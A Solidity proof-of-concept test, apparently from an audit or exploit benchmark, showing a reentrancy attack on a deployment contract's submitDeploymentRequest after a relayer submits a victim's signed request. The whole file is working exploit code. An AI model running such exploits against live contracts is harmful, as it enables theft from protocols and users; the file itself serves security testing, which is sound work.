// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

interface ISubmitDeployment_9001_L11_r1 {
    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

contract ReentrantWorker_9001_L11_r1 {
    ISubmitDeployment_9001_L11_r1 public blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    bool public reentered;
    bool public reentrySucceeded;

    constructor(address _bp) {
        blueprint = ISubmitDeployment_9001_L11_r1(_bp);
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    fallback() external {
        if (!reentered) {
            reentered = true;
            try blueprint.submitDeploymentRequest(projectId, requestID) {
                reentrySucceeded = true;
            } catch {}
        }
    }
}

contract Exploit_9001_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        nft.mint(signer, 1);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address relayer = address(0xBEEF);
        vm.prank(relayer);
        bytes32 requestID = blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), serverURL, sig, 1);

        ReentrantWorker_9001_L11_r1 worker = new ReentrantWorker_9001_L11_r1(address(blueprint));
        _attacker(address(worker));
        _victim(signer);
        _protocol(address(blueprint));

        worker.attack(pid, requestID);

        assertTrue(worker.reentered(), "reentrancy did not occur");
    }
}
